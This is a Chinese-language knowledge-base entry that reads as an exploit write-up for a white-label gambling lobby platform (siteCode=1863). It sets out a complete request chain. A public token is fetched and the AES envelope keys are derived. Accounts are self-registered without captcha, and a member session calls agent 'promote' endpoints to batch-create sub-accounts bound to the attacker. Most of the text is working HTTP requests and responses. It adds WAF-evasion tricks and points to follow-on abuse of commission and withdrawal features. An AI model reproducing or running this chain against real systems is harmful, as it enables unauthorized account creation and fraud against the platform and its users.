# WG-lobby 白标盘 siteCode=1863：普通会员会话越权批量建下级账号（promote 命名空间函数级鉴权缺失）

## 0. 与本库同端点条目的区别（先看，别抄错结论）

| | kb 786 / 790 / 797 / 800 / 805 | 本条（siteCode=1863） |
|---|---|---|
| 调用身份 | **匿名**：token=公开 staticToken，k1 信封，无 uid | **account_type=2 普通会员会话**：token=session_key，kuid 信封，带 x-object-id uid |
| 建号结果 | 账号落库（或继续拿会员会话） | 账号落库，且 parentId/parentUsername **被服务端强制绑到攻击者 uid** |
| 父账号读面 | directMembers=0、agentLevel=0、"作用域为空" | report/indexDirect 真实回显下级；indexInfoV2 directMembers 0→2→7；agentBasic promoteLevelId 0→1(LV1) |
| 结论 | 建号原语 / 会话原语 | **越权写数据面 + 身份位移**（不校验功能级权限） |

两者不可互相替代：匿名建号不会给父账号绑定关系；会员会话建号才会产生真实上下级。

**边界（别夸大）**：accountType 传 5/9/1/3/0 均被接受并建号成功，但新账号登录回显恒为 `account_type=2`，
没有取得代理(Agent)角色、没有代理后台权限。本条定级依据是「普通会员可调用代理专属写接口并产生真实从属数据」。

## 1. 前置条件

1. `/hall/api` 前缀可达。入口前端与真实后端可能不同域，以后端为准
   （本例入口 http://<ELB>:12478/home/register?id=<id>，后端 https://<CDN_HOST>）。
2. 头：`siteCode: 1863`、`currency: USDT`（该户启用的币种，写错会回 410099 / currency closed，不是已修复）。
3. 一个 `account_type=2` 的普通会员会话，两种取得方式任选：
   - `POST /hall/api/member/register%0a` 零验证码自铸（本条目实测路径）；
   - 任一已有普通会员账号登录换 `session_key` + `uid`。
4. 信封机制（两套键，选错必 41060）：
   - 无会话路由（getSysInfo / register / login）：`k1 = md5(staticToken + md5hex(staticToken))[2:18]`
     - `staticToken` = 匿名 `GET /hall/api/gohal/getSysInfo?os_type=4` 的 `data.token`，平台级公开值，**不是用户凭据**
   - 有会话路由（agent/promote/**）：`kuid = md5(session_key + str(uid))[:16]`
   - 统一：`AES-128-CBC`，`IV=b"5421698523412578"`，zeroPad，base64；头 `x-data-mode: chipher`、`Content-Type: text/plain`
5. python3 + pycryptodome；本机有系统代理时 `requests.trust_env=False` / `curl --noproxy '*'`（否则代理页假 200）。

## 2. 复现步骤

### 2.1 匿名取公开 staticToken

```http
GET /hall/api/gohal/getSysInfo?os_type=4 HTTP/1.1
Host: <CDN_HOST>
siteCode: 1863
currency: USDT
```

取 `data.token` → `<STATIC_TOKEN>`，派生 `k1`。

### 2.2 自铸普通会员会话（零验证码）

```http
POST /hall/api/member/register%0a HTTP/1.1
Host: <CDN_HOST>
siteCode: 1863
currency: USDT
token: <STATIC_TOKEN>
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "loginId":"<MEMBER>","username":"<MEMBER>","passwd":"<REDACTED>",
  "accountType":2,"currency":"USDT","clientType":5,"os_type":4,"registerType":1
})))>
```

```json
200 {"code":1,"data":{"userId":520261388,"session_key":"<SESSION_KEY>","account_type":2}}
```

记下 `uid` 与 `session_key`，派生 `kuid`。

### 2.3 用会员会话调代理写接口（核心）

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <CDN_HOST>
siteCode: 1863
currency: USDT
token: <SESSION_KEY>
x-data-mode: chipher
x-object-id: {"uid":"<UID>","browserLanguage":"zh-CN"}
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({
  "accountType":2,
  "list":[{"username":"<SUB1>","password":"<REDACTED>"}]
})))>
```

```json
200 {"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"<SUB1>","password":"<REDACTED>"}],"failedList":null}}
```

单号版本同样放行：

```http
POST /hall/api/agent/promote/createAccountV2 HTTP/1.1
（同上头，kuid 信封）

{"username":"<SUB2>","password":"<REDACTED>","nickname":"x","remark":"x","phone":"","rateList":[]}
```

```json
200 {"code":1,"data":{"username":"","password":""}}
```

> 注意：`createAccountV2` 回显里的 username/password 为空串不代表失败，账号已落库，必须用登录步骤验真。

### 2.4 验证新账号真实存在，且父子关系被强制绑定

```http
POST /hall/api/member/login%0a HTTP/1.1
Host: <CDN_HOST>
siteCode: 1863
token: <STATIC_TOKEN>
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "username":"<SUB1>","userpass":"<REDACTED>","loginType":1,"os_type":4
})))>
```

```json
200 {"code":1,"data":{"account_type":2,
  "parentId":520261388,"parentUsername":"<MEMBER>","session_key":"<SUB_SESSION>"}}
```

`parentId` 指向攻击者自铸账号、`parentUsername` 指其用户名 —— 绑定由服务端完成，请求里从未传过。

### 2.5 在父账号数据面确认写面生效

```http
POST /hall/api/agent/promote/report/indexDirect HTTP/1.1
Host: <CDN_HOST>
siteCode: 1863
token: <SESSION_KEY>
x-object-id: {"uid":"<UID>"}
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({})))>
```

```json
200 {"code":1,"data":{"list":[
  {"userIdx":940998964,"account":"<SUB1>","registerTime":1794498680,"deposit":0,"validBet":0},
  {"userIdx":299264257,"account":"<SUB2>"}
],"totalRecords":2}}
```

配套两个计数器：
- `POST /hall/api/agent/promote/indexInfoV2` → `directMembers`: 0 → 2（再批量建 5 个后 =7）
- `POST /hall/api/agent/promote/agentBasic` → 建号前 `{"promoteLevelId":0}`；建号后
  `{"parentUserIdx":0,"promoteLevelId":1,"promoteLevelName":"LV1","isProAgent":false}`

### 2.6 阴性对照：证明不是全站放行

同会话打 credit 命名空间全部常量异常：

```http
POST /hall/api/agent/credit/agentCenter/createAccount   （空 body 与全参 body 均试）
POST /hall/api/agent/credit/agentCenter/checkBatchCreateAccount
POST /hall/api/agent/credit/rebate/*
POST /hall/api/agent/credit/childManage
POST /hall/api/agent/credit/setDefaultRebateRate
```

```json
200 {"errorCode":41060,"code":0,"msg":"操作失败(error : <随机16位hex>)"}
```

即缺陷定位在 **promote 命名空间这批路由缺功能级权限校验**，不是整站/整网关放行。

## 3. 判据

| 现象 | 结论 |
|---|---|
| promote/batchCreateAccount 200 + `code=1` + `succeedList[{username,password}]` | 越权建号成立，账号已落库 |
| createAccountV2 200 + `code=1`（data 里 username/password 为空串） | 同样已落库，必须用登录验真 |
| 新号 login%0a 回 `parentId=<攻击者uid>` + `parentUsername=<攻击者用户名>` | 服务端强制绑定父子关系成立 |
| 父账号 report/indexDirect 出现新号、totalRecords/directMembers 增长 | 写面真实影响数据面 |
| agentBasic 的 promoteLevelId 0→1(LV1) | 身份位移成立（仍非 Agent 角色） |
| credit 命名空间恒回 41060 + 随机 hex | 阴性对照通过，缺陷限于 promote 命名空间 |
| 任意请求回 41060 | 优先怀疑信封键/填充错误（有会话路由用了 k1，或反之），**不是权限拒绝** |

## 4. 常见失败原因

1. **信封键选错**：agent/promote/** 是会话路由，必须 `kuid=md5(session_key+uid)[:16]`；
   用 k1 会回 41060（"Packet analysis error"），容易被误判成"没权限/已修复"。
2. **漏 `x-object-id`**：带 uid 的 JSON 头缺失时读面为空或行为不一致。
3. **边缘 403**（13B "403 forbidden"）：POST + 敏感精确路径可能命中 WAF，尝试加 `x-version: 9`
   或路径尾 `%0a`（register/login 的 `%0a` 即由此而来）。
4. **走系统代理**：拿到代理页的假 200 或假空体，必须 `--noproxy '*'` / `trust_env=False`。
5. **currency 与租户不符**：回 410099 / currency closed，不是接口关闭。
6. **把 createAccountV2 的空回显当成失败**：必须以登录 + indexDirect 为准。
7. **以为拿到了代理后台**：login 回显 account_type 恒为 2，isProAgent=false，不要按"提权到 agent"上报。

## 5. 影响边界

- **成立**：普通会员（account_type=2）可批量创建真实下级账号；新账号可正常登录；
  父子关系由服务端强制绑定；父账号的直属下级列表、directMembers 计数、promoteLevelId(LV1) 均真实变化。
  这构成数据面越权与"推广者"身份位移，可用于后续佣金/返利/下级管理类接口的进一步利用。
- **不成立**：未取得代理(Agent)角色或代理后台；accountType 5/9/1/3/0 变体全部被强制降级为 2；
  没有管理端、出金、改址、加款权限。别写成"提权到代理"。
- **复现纪律**：验证只建 1–2 个号，确认 parentId 与 indexDirect 即可；不要批量往生产库塞数据。

## 6. 关联

- kb 786 / 790 / 797 / 800 / 805：同端点/同族的**匿名**建号与会话链（k1 信封），与本条构成"匿名 vs 会员会话"对照。
- kb 647（`member/register%0a` 零验证码注册）：本条 2.2 用的铸号原语。
- kb 700 / kb 679：拿到普通会员会话后的资金侧落点（转账确认、出金地址绑定）。
- kb 626：同 siteCode=1863 的后台上传零鉴权（同租户其它面）。